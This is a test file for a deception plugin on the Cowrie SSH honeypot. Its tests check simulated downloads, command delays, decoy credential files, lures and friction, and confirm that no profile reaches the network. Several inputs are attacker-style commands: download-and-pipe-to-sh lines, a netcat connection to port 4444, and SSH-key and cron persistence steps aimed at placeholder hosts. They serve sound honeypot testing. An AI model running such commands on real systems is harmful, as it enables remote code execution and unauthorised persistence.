"""twisted.trial tests of every deception module against a real Cowrie 3.1.5 shell (run in the image build).

Each test drives ``HoneyPotInteractiveProtocol`` (Cowrie's own shell, filesystem and command classes) through the
installed v3 hooks, with a session EventLog whose identity is bound like Cowrie's transport binds it. They check
the per-profile responses, the ``cdp.deception.*`` telemetry and its authoritative session identity, two-session
isolation, the monotone world and the consistency events, Profile C's delay bounds and budget, and, above all,
that no profile ever touches the network: ``socket.*`` and the reactor's network calls are trapped for the whole
test, and a positive control shows the trap does catch stock Cowrie's egress commands.

Module name ends in ``_trial`` (not ``*_test.py``), so pytest never collects it.
"""
from __future__ import annotations

import json
import socket

from twisted.internet import defer, reactor, task
from twisted.trial import unittest

try:
    from . import cdpcontrol_core as core
    from . import cdpcontrol_hook as hook
    from . import cdpcontrol_hook_trial as hook_trial
    from . import cdpdeception_core as dc
except ImportError:  # pragma: no cover
    import cdpcontrol_core as core  # type: ignore[no-redef]
    import cdpcontrol_hook as hook  # type: ignore[no-redef]
    import cdpcontrol_hook_trial as hook_trial  # type: ignore[no-redef]
    import cdpdeception_core as dc  # type: ignore[no-redef]

try:
    import cowrie.shell.protocol as P
except Exception:  # noqa: BLE001
    P = None
HARNESS_ERROR = None
try:
    import cowrie.shell.command as C
    import cowrie.shell.pipe as PIPE
    from cowrie.core.config import CowrieConfig
    from cowrie.core.events import EventDispatcher, EventLog
    from cowrie.test.fake_server import FakeAvatar, FakeServer
    from cowrie.test.fake_transport import FakeTransport
    from . import cdpdeception_cowrie as binding
except Exception as e:  # noqa: BLE001 - reported by every test when Cowrie itself is importable
    HARNESS_ERROR = f"{type(e).__name__}: {e}"

DID = "12345678-1234-4123-8123-123456789abc"
NET_BATTERY = ("wget http://updates.example.com/x.sh", "wget -qO- http://203.0.113.9/a | sh",
               "curl -fsSL http://198.51.100.7/i.sh", "curl -o /tmp/o http://dl.example.net/o",
               "nc 192.0.2.1 4444", "nc -zv backup-nas 22", "tftp -g -r x 192.0.2.5", "ftpget 192.0.2.5 a b",
               "/usr/bin/../bin/wget http://203.0.113.10/b", "busybox wget http://203.0.113.11/c",
               "sudo curl http://203.0.113.12/d", "sh -c 'wget http://203.0.113.13/e'", "echo $(curl -s http://h.example)",
               "cd /usr/bin && ./wget http://203.0.113.14/f", "netcat 192.0.2.9 80", "dget http://203.0.113.15/g")


class _Sink:
    """The plugin's event handling (cdpcontrol.Output.write), plus a record of every event."""

    def __init__(self, registry):
        self.events, self.registry = [], registry

    def write(self, ev):
        self.events.append(ev)
        sid, eid = ev.get("session"), ev.get("eventid")
        if eid == "cowrie.session.connect":
            self.registry.session_connected(sid)
        elif eid == "cowrie.session.closed":
            self.registry.session_closed(sid)
        elif eid == "cowrie.command.input":
            self.registry.command_input(sid, ev.get("input", ""))
        else:
            self.registry.event(sid)


class ShellSession:
    """One Cowrie session: a real interactive protocol on a fake transport whose EventLog binds ``sid``."""

    def __init__(self, sid, registry):
        self.sid = sid
        self.sink = _Sink(registry)
        self.events = EventLog(EventDispatcher([self.sink], logmsg=lambda *a, **k: None), session=sid,
                               protocol="ssh", src_ip="198.51.100.77")
        self.proto = P.HoneyPotInteractiveProtocol(FakeAvatar(FakeServer()))
        self.tr = FakeTransport("", "31337")
        self.tr.events = self.events
        pt = self.tr.transport.session.conn.transport
        pt.transportId = sid
        pt.events = self.events
        self.events.dispatch("cowrie.session.connect", "New connection")
        self.proto.makeConnection(self.tr)
        self.mark = len(self.tr.value())

    def run(self, line: str) -> str:
        self.mark = len(self.tr.value())
        self.proto.lineReceived(line.encode())
        return self.out()

    def out(self) -> str:
        return self.tr.value()[self.mark:].decode("utf-8", "replace")

    def cdp(self, eventid=None):
        return [e for e in self.sink.events if str(e.get("eventid", "")).startswith("cdp.deception.")
                and (eventid is None or e["eventid"] == eventid)]

    def close(self):
        try:
            self.proto.connectionLost()
        finally:
            self.events.session_closed(0)


class NetTrap:
    """Every way Cowrie or Twisted could open a connection or resolve a name raises and is recorded."""

    def __init__(self, test):
        self.calls = []

        def trap(name):
            def f(*a, **k):
                self.calls.append(name)
                raise OSError(f"cdp trial: network call {name} trapped")
            return f
        for name in ("socket", "create_connection", "getaddrinfo", "gethostbyname", "gethostbyname_ex"):
            test.patch(socket, name, trap(f"socket.{name}"))
        for name in ("connectTCP", "connectSSL", "connectUNIX", "connectUDP", "listenUDP", "resolve"):
            if hasattr(reactor, name):
                test.patch(reactor, name, trap(f"reactor.{name}"))


class DeceptionTrialBase(unittest.TestCase):
    timeout = 30
    install_hooks = True

    def setUp(self):
        hook_trial.require_cowrie(self, P)
        if HARNESS_ERROR is not None:
            self.fail(f"the Cowrie test harness is not importable: {HARNESS_ERROR}")
        downloads = self.mktemp()                     # stock redirections keep a backing file in download_path
        import os
        os.makedirs(downloads)
        for option, value in (("internet_facing_ip", "10.20.30.40"), ("internet_facing_ipv6", ""),
                              ("download_path", downloads)):
            had = CowrieConfig.has_option("honeypot", option)
            old = CowrieConfig.get("honeypot", option) if had else None
            CowrieConfig.set("honeypot", option, value)
            self.addCleanup(self._restore_option, option, had, old)
        self.registry = core.Registry(instance_id="trial", clock=self._now, seed_fn=lambda sid: 7)
        self.registry.set_applicable(core.PROFILES)
        self.content = dc.load_content(hook_trial.content_dir())
        self.binder = binding.Binder(self.registry, self.content)
        self.errors = []
        if self.install_hooks:
            base = P.HoneyPotBaseProtocol
            original = hook.install(base, self.registry, self.binder, lambda k, s: self.errors.append((k, s)))
            self.addCleanup(hook.uninstall, base, original)
            original_r = hook.install_redirect_hook(PIPE.PipeProtocol, self.binder,
                                                    lambda k, s: self.errors.append((k, s)))
            self.addCleanup(hook.uninstall_redirect_hook, PIPE.PipeProtocol, original_r)
        self.clock = task.Clock()
        self.patch(C, "reactor", self.clock)          # command delays run on a deterministic clock
        self.trap = NetTrap(self)
        self.t = 1000.0

    def _now(self):
        return self.t

    @staticmethod
    def _restore_option(option, had, old):
        if had:
            CowrieConfig.set("honeypot", option, old)
        else:
            CowrieConfig.remove_option("honeypot", option)

    def tearDown(self):
        self.assertEqual(self.trap.calls, [], "a deception profile reached the network layer")
        self.assertEqual(self.errors, [])
        self.assertEqual(self.binder.errors, 0)

    def session(self, sid, profile=None):
        s = ShellSession(sid, self.registry)
        self.addCleanup(s.close)
        if profile is not None:
            self.apply(s, profile)
        return s

    def apply(self, s, profile):
        result = self.registry.apply(s.sid, profile, DID)
        self.assertTrue(result.ok, result)
        action = next(a for a, p in dc.ACTION_TO_PROFILE.items() if p == profile)
        self.binder.on_applied(s.sid, result, {"action_id": action, "decision_id": DID})
        return result

    def assert_identity(self, s):
        events = s.cdp()
        self.assertTrue(events)
        for e in events:
            self.assertEqual((e["session"], e["src_ip"], e["protocol"]), (s.sid, "198.51.100.77", "ssh"), e)
            self.assertEqual(set(dc.COMMON_EVENT_FIELDS) | set(dc.EVENT_FIELDS[e["eventid"]]) <= set(e), True, e)
            self.assertEqual(e["extension_version"], core.EXTENSION_VERSION)
            json.dumps(e)


class NetworkModuleTests(DeceptionTrialBase):
    def test_a_session_without_an_entry_answers_offline(self):
        s = self.session("neta00000001")
        out = s.run("wget http://updates.example.com/x.sh; echo rc=$?")
        self.assertIn("Temporary failure in name resolution", out)
        self.assertIn("rc=4", out)
        out = s.run("curl http://198.51.100.9/; echo rc=$?")
        self.assertIn("curl: (7) Failed to connect to 198.51.100.9 port 80", out)
        self.assertIn("rc=7", out)
        self.assertIn("Network is unreachable", s.run("nc 192.0.2.1 80"))
        self.assertIn("bad address 'nowhere.example'", s.run("tftp -g -r x nowhere.example"))
        self.assertIn("can't connect to remote host (192.0.2.4)", s.run("ftpget 192.0.2.4 a b"))
        out = s.run("cd /usr/bin; ./wget http://203.0.113.5/a; echo rc=$?")
        self.assertIn("Connecting to 203.0.113.5:80... failed: Network is unreachable.", out)
        blocked = s.cdp(dc.EV_NET_BLOCKED)
        self.assertEqual({e["mode"] for e in blocked}, {"offline"})
        self.assertIn("updates.example.com", {e["host"] for e in blocked})
        self.assertEqual(s.cdp(dc.EV_NET_BLOCKED)[0]["profile"], "PROFILE_A")
        self.assert_identity(s)

    def test_safe_baseline_denies_every_egress_command(self):
        s = self.session("safe00000001", dc.SAFE_BASELINE)
        out = s.run("wget http://203.0.113.5/a; echo rc=$?")
        self.assertIn("wget: command not found", out)
        self.assertIn("rc=127", out)
        self.assertIn("command not found", s.run("/usr//bin/curl http://203.0.113.5/"))
        self.assertTrue(any(e["eventid"] == "cowrie.command.failed" for e in s.sink.events))
        self.assertEqual({e["mode"] for e in s.cdp(dc.EV_NET_BLOCKED)}, {"deny"})
        self.assertIn("root", s.run("ls -la /"))

    def test_profile_b_simulates_downloads_execution_and_packages(self):
        s = self.session("profb0000001", "PROFILE_B")
        out = s.run("wget http://203.0.113.80/bins/x86; echo rc=$?")
        self.assertIn("200 OK", out)
        self.assertIn("‘x86’ saved [1024/1024]", out)
        self.assertIn("rc=0", out)
        self.assertIn("1024", s.run("ls -la x86"))
        out = s.run("chmod +x x86; ./x86; echo rc=$?")
        self.assertIn("rc=0", out)
        self.assertNotIn("Exec format error", out)
        sim = s.cdp(dc.EV_DOWNLOAD_SIMULATED)[0]
        self.assertEqual((sim["tool"], sim["host"], sim["path"], sim["size"]), ("wget", "203.0.113.80", "/root/x86", 1024))
        ex = s.cdp(dc.EV_EXEC_SIMULATED)[0]
        self.assertEqual((ex["path"], ex["source_url"]), ("/root/x86", "http://203.0.113.80/bins/x86"))
        out = s.run("curl -s http://dl.example.net/i.sh | sh; echo rc=$?")
        self.assertIn("rc=0", out)
        self.assertEqual(s.cdp(dc.EV_EXEC_SIMULATED)[-1]["path"], None)
        out = s.run("curl -o out.sh http://dl.example.net/a.sh")
        self.assertIn("% Total", out)
        self.assertIn("cdp-placeholder sh v1", s.run("cat out.sh"))
        self.assertIn("Setting up nmap", s.run("apt-get install -y nmap"))
        self.assertEqual(s.cdp(dc.EV_PKG_SIMULATED)[-1]["packages"], ["nmap"])
        self.assertIn("Successfully installed requests-", s.run("pip install requests"))
        self.assertIn("Network is unreachable", s.run("nc 192.0.2.1 4444"))        # nc never simulates a listener
        self.apply(s, "PROFILE_A")                                                # monotone: the file stays
        out = s.run("./x86; echo rc=$?")
        self.assertIn("cannot execute binary file", out)
        classes = {e["command_class"] for e in s.cdp(dc.EV_INCONSISTENCY)}
        self.assertIn("exec_simulated_file", classes)
        self.assert_identity(s)


class NoSocketTests(DeceptionTrialBase):
    def test_no_profile_ever_opens_a_socket(self):
        for i, profile in enumerate(core.PROFILES):
            s = self.session(f"nosock{i:06d}", profile)
            for line in NET_BATTERY:
                s.run(line)
            self.clock.advance(400)                    # Profile C: let every delayed command run
            self.assertEqual(self.trap.calls, [], profile)
            self.assertTrue(s.cdp(dc.EV_NET_BLOCKED) or s.cdp(dc.EV_DOWNLOAD_SIMULATED), profile)


class TrapPositiveControlTests(DeceptionTrialBase):
    """Without the hooks, stock Cowrie's wget and curl do reach the trapped layer (a .invalid name, so even a missed
    trap could only cause a local DNS query that cannot resolve)."""
    install_hooks = False

    def tearDown(self):
        self.flushLoggedErrors()
        for call in reactor.getDelayedCalls():          # Twisted's DNS resolver re-reads resolv.conf every 60 s
            if "maybeParseConfig" in repr(call.func) and call.active():
                call.cancel()

    @defer.inlineCallbacks
    def test_the_trap_catches_stock_egress(self):
        s = self.session("ctrl00000001")
        s.run("wget http://cdp-trial-positive-control.invalid/x")
        s.run("curl http://cdp-trial-positive-control.invalid/y")
        for _ in range(20):
            if self.trap.calls:
                break
            yield task.deferLater(reactor, 0.1, lambda: None)
        self.assertTrue(self.trap.calls, "stock egress commands never reached the trapped network layer")


class DelayModuleTests(DeceptionTrialBase):
    def test_commands_answer_after_a_bounded_delay(self):
        s = self.session("profc0000001", "PROFILE_C")
        out = s.run("echo hello")
        self.assertNotIn("hello", out)
        self.clock.advance(dc.DELAY_MAX_MS / 1000.0)
        self.assertIn("hello", s.out())
        for _ in range(5):
            s.run("id")
            self.clock.advance(dc.DELAY_CAP_MS / 1000.0)
        delays = s.cdp(dc.EV_DELAY_APPLIED)
        self.assertEqual(len(delays), 6)
        self.assertTrue(all(dc.DELAY_MIN_MS <= e["delay_ms"] <= dc.DELAY_MAX_MS for e in delays))
        self.assertEqual(delays[-1]["budget_left_ms"], dc.DELAY_BUDGET_MS - sum(e["delay_ms"] for e in delays))
        self.assert_identity(s)

    def test_input_typed_during_a_delay_waits_and_ctrl_c_cancels(self):
        s = self.session("profc0000002", "PROFILE_C")
        s.run("sleep 0")
        s.proto.lineReceived(b"echo queued")                 # typed while sleep waits for its delay
        self.assertNotIn("queued\r\n", s.out())
        self.clock.advance(dc.DELAY_CAP_MS / 1000.0)         # sleep runs, then the queued echo waits its own delay
        self.clock.advance(dc.DELAY_CAP_MS / 1000.0)
        self.assertIn("queued", s.out())
        s.run("id")
        s.proto.handle_CTRL_C()                              # CTRL-C during the delay: the command never runs
        self.clock.advance(dc.DELAY_CAP_MS / 1000.0)
        self.assertIn("^C", s.out())
        self.assertNotIn("uid=0", s.out())

    def test_lines_typed_ahead_of_a_command_that_exits_at_once_are_kept_as_stock(self):
        # OT-09 run 1 (D-242): lines typed during the delay of a command that finishes inside start() (echo) were
        # dropped. Stock Cowrie queues a line typed while a command runs on the shell: logged at once, run after
        # the command, in order, with no prompt in between.
        s = self.session("profc0000005", "PROFILE_C")
        s.run("echo cdp-first")
        s.proto.lineReceived(b"echo cdp-second")             # typed ahead, as a paste or a fast typist would
        s.proto.lineReceived(b"echo cdp-third")
        inputs = [e["input"] for e in s.sink.events if e.get("eventid") == "cowrie.command.input"]
        self.assertEqual(inputs[-3:], ["echo cdp-first", "echo cdp-second", "echo cdp-third"])   # logged on arrival
        self.assertNotIn("cdp-first", s.out())
        for _ in range(3):                                   # each queued command waits its own delay
            self.clock.advance(dc.DELAY_CAP_MS / 1000.0)
        out = s.out()
        self.assertTrue(0 <= out.index("cdp-first") < out.index("cdp-second") < out.index("cdp-third"), out)
        prompt = out[out.rindex("\n") + 1:]
        self.assertTrue(prompt.strip(), out)                 # the session ends at a prompt
        self.assertNotIn(prompt, out[out.index("cdp-first"):out.index("cdp-third")])
        self.assertEqual(len(s.cdp(dc.EV_DELAY_APPLIED)), 3)
        self.assert_identity(s)

    def test_lines_left_unread_by_a_reader_go_to_the_next_reader(self):
        s = self.session("profc0000006", "PROFILE_C")
        s.run("cat /etc/hosts")                              # cat reads typed input, but with a file it exits at once
        s.proto.lineReceived(b"echo cdp-after-cat")
        for _ in range(2):
            self.clock.advance(dc.DELAY_CAP_MS / 1000.0)
        out = s.out()
        self.assertIn("localhost", out)
        self.assertIn("cdp-after-cat", out)
        self.assertLess(out.index("localhost"), out.index("cdp-after-cat"))
        inputs = [e["input"] for e in s.sink.events if e.get("eventid") == "cowrie.command.input"]
        self.assertEqual(inputs[-1], "echo cdp-after-cat")   # run by the shell, not swallowed

    def test_a_reader_still_running_gets_the_lines_typed_during_its_delay(self):
        s = self.session("profc0000007", "PROFILE_C")
        s.run("cat")                                         # cat without a file reads typed lines
        s.proto.lineReceived(b"cdp-stdin-line")
        self.clock.advance(dc.DELAY_CAP_MS / 1000.0)
        out = s.out()
        self.assertIn("cdp-stdin-line", out)                 # cat wrote it back
        self.assertNotIn("command not found", out)           # the shell did not run it
        inputs = [e for e in s.sink.events if e.get("eventid") == "cowrie.session.input"]
        self.assertEqual([e["input"] for e in inputs], ["cdp-stdin-line"])
        s.proto.handle_CTRL_C()

    def test_the_budget_runs_out_and_stops_delaying(self):
        s = self.session("profc0000003", "PROFILE_C")
        self.registry.state_of(s.sid).delay_spent_ms = dc.DELAY_BUDGET_MS - 100
        s.run("id")
        self.clock.advance(1)
        self.assertIn("uid=0", s.out())
        out = s.run("echo nodelay")
        self.assertIn("nodelay", out)                                      # budget spent: immediate
        last = s.cdp(dc.EV_DELAY_APPLIED)
        self.assertEqual([e["budget_exhausted"] for e in last], [True, True])
        self.assertEqual(last[-1]["delay_ms"], 0)
        self.assertTrue(self.registry.session_info(s.sid)["delay_budget_exhausted"])

    def test_wrapper_commands_are_delayed_once(self):
        s = self.session("profc0000004", "PROFILE_C")
        s.run("sudo id")
        self.clock.advance(dc.DELAY_CAP_MS / 1000.0)
        self.assertIn("uid=0", s.out())
        self.assertEqual(len(s.cdp(dc.EV_DELAY_APPLIED)), 1)


class DecoyModuleTests(DeceptionTrialBase):
    def test_decoys_appear_are_read_and_copied_with_telemetry(self):
        s = self.session("profd0000001")
        self.assertIn("No such file", s.run("ls /root/.aws"))
        self.apply(s, "PROFILE_D")
        self.assertIn("credentials", s.run("ls -la /root/.aws"))
        out = s.run("cat /root/.aws/credentials")
        self.assertIn("AKIA-CDPDECOY-AWS01", out)
        s.run("cat /root/.aws/credentials")
        s.run("head -n 2 /var/backups/db_dump.sql")
        s.run("cp /root/.my.cnf /tmp/m")
        self.assertIn("cdpdecoy-MYSQL01", s.run("cat /tmp/m"))
        access = [(e["decoy_id"], e["operation"]) for e in s.cdp(dc.EV_DECOY_ACCESS)]
        self.assertEqual(access.count(("D-AWS", "cat")), 1)
        self.assertIn(("D-DBDUMP", "head"), access)
        self.assertIn(("D-MYCNF", "cp"), access)
        self.apply(s, "PROFILE_A")                                          # monotone world
        self.assertIn("passwords.txt", s.run("ls /home/phil"))
        self.assertIn("curl: (7) Failed to connect", s.run("curl http://203.0.113.4/"))
        self.assert_identity(s)

    def test_existing_files_are_never_overwritten(self):
        s = self.session("profd0000002")
        s.run("mkdir -p /root/.aws; echo mine > /root/.aws/credentials")
        self.apply(s, "PROFILE_D")
        self.assertIn("mine", s.run("cat /root/.aws/credentials"))
        self.assertNotIn("AKIA", s.run("cat /root/.aws/credentials"))


class BreadcrumbModuleTests(DeceptionTrialBase):
    def test_lures_appear_and_following_one_is_recorded(self):
        s = self.session("profe0000001")
        before = s.run("cat /etc/hosts")
        self.assertNotIn("corp.internal", before)
        self.apply(s, "PROFILE_E")
        hosts = s.run("cat /etc/hosts")
        self.assertIn("192.0.2.21\tdb-prod-01.corp.internal", hosts)
        self.assertIn("127.0.0.1", hosts)
        self.assertIn("backup-nas", s.run("cat /root/.bash_history"))
        self.assertIn("192.0.2.35", s.run("arp -a"))
        self.assertIn("192.0.2.130", s.run("ip addr"))
        self.assertIn("192.0.2.21:5432", s.run("netstat -an"))
        self.assertIn("10.20.30.40", s.run("ifconfig"))                    # eth0 keeps stock's address
        out = s.run("ssh admin@db-prod-01")
        self.assertIn("admin@db-prod-01's password:", out)
        for _ in range(3):
            s.proto.lineReceived(b"secret")
        self.assertIn("Permission denied (publickey,password)", s.out())
        s.run("ping -c 1 jump01")
        lure = {(e["lure_id"], e["tool"]) for e in s.cdp(dc.EV_LURE_FOLLOWED)}
        self.assertEqual(lure, {("L-DB01", "ssh"), ("L-JUMP", "ping")})
        self.assertIn("hosts", {e["command_class"] for e in s.cdp(dc.EV_INCONSISTENCY)})   # /etc/hosts read before
        self.assertTrue(s.cdp(dc.EV_TEMPLATE_SERVED))
        self.assertIn("curl: (7) Failed to connect", s.run("curl http://192.0.2.21/"))
        self.assertIn(("L-DB01", "curl"), {(e["lure_id"], e["tool"]) for e in s.cdp(dc.EV_LURE_FOLLOWED)})
        self.assert_identity(s)


class FrictionModuleTests(DeceptionTrialBase):
    def test_persistence_and_privilege_operations_fail_plausibly(self):
        s = self.session("proff0000001", "PROFILE_F")
        out = s.run("echo ssh-ed25519 AAAA >> /root/.ssh/authorized_keys; echo rc=$?")
        self.assertIn("/root/.ssh/authorized_keys: Operation not permitted", out)
        self.assertIn("No such file", s.run("cat /root/.ssh/authorized_keys"))
        out = s.run("echo '* * * * * x' > /tmp/c; crontab /tmp/c; echo rc=$?")
        self.assertIn("rename: Operation not permitted", out)
        self.assertIn("rc=1", out)
        self.assertIn("no crontab for root", s.run("crontab -l"))
        self.assertIn("cannot lock /etc/passwd", s.run("useradd bob"))
        self.assertIn("Operation not permitted while setting flags", s.run("chattr +i /etc/passwd"))
        self.assertIn("Failed to enable unit", s.run("systemctl enable backdoor"))
        self.assertIn("changing permissions of '/etc/shadow'", s.run("chmod 777 /etc/shadow"))
        self.assertIn("tee: /root/.bashrc: Operation not permitted", s.run("echo x | tee -a /root/.bashrc"))
        out = s.run("sudo id")
        self.assertIn("[sudo] password for root:", out)
        for _ in range(3):
            s.proto.lineReceived(b"guess")
        self.assertIn("sudo: 3 incorrect password attempts", s.out())
        self.assertIn("root", s.run("ls -la /"))                            # everything else is stock
        classes = {(e["operation_class"], e["tool"]) for e in s.cdp(dc.EV_FRICTION)}
        self.assertTrue({("persistence_ssh_key", "redirect"), ("persistence_cron", "crontab"),
                         ("account_change", "useradd"), ("privilege_escalation", "sudo")} <= classes)
        self.apply(s, "PROFILE_A")
        out = s.run("echo key >> /root/.ssh/authorized_keys; echo rc=$?")
        self.assertNotIn("Operation not permitted", out)                    # friction belongs to F only
        self.assert_identity(s)


class TemplateModuleTests(DeceptionTrialBase):
    def test_contextual_templates_by_command_and_arguments(self):
        s = self.session("profg0000001")
        stock_uptime = s.run("uptime")
        self.assertIn("load average: 0.00", stock_uptime)
        cpu_before = s.run("cat /proc/cpuinfo")
        self.apply(s, "PROFILE_G")
        self.assertIn("load average: 0.62, 0.55, 0.49", s.run("uptime"))
        self.assertIn("/usr/sbin/mariadbd", s.run("ps aux"))
        self.assertIn("PPID", s.run("ps -ef"))
        self.assertIn("nginx.service - A high performance web server", s.run("systemctl status nginx"))
        out = s.run("systemctl status nosuchsvc; echo rc=$?")
        self.assertIn("Unit nosuchsvc.service could not be found.", out)
        self.assertIn("rc=4", out)
        runtime = next(iter(self.content.template_exact))                  # the container CLI of the templates
        self.assertIn("app-web", s.run(f"{runtime} ps"))
        self.assertIn("/dev/vda1", s.run("df -h"))
        self.assertIn("127.0.0.1:3306", s.run("netstat -tulpn"))
        self.assertEqual(s.run("cat /proc/cpuinfo"), cpu_before)           # hardware facts stay stock
        self.assertIn("command not found", s.run(f"{runtime} run alpine"))  # unknown pattern: stock (none)
        ids = {e["template_id"] for e in s.cdp(dc.EV_TEMPLATE_SERVED)}
        self.assertTrue({"g_uptime", "g_ps_aux", "g_systemctl_status_nginx", "g_docker_ps"} <= ids)
        incons = s.cdp(dc.EV_INCONSISTENCY)
        self.assertEqual([(e["command_class"], e["previous_profile"]) for e in incons], [("uptime", "PROFILE_A")])
        self.assert_identity(s)


class IsolationTests(DeceptionTrialBase):
    def test_only_the_targeted_session_changes(self):
        a, b = self.session("isoa00000001"), self.session("isob00000001")
        self.apply(a, "PROFILE_G")
        self.assertIn("0.62", a.run("uptime"))
        self.assertIn("0.00", b.run("uptime"))
        self.apply(a, "PROFILE_D")
        self.assertIn("credentials", a.run("ls /root/.aws"))
        self.assertIn("No such file", b.run("ls /root/.aws"))
        self.assertEqual(b.cdp(), [])
        self.assertTrue(all(e["session"] == a.sid for e in a.cdp()))
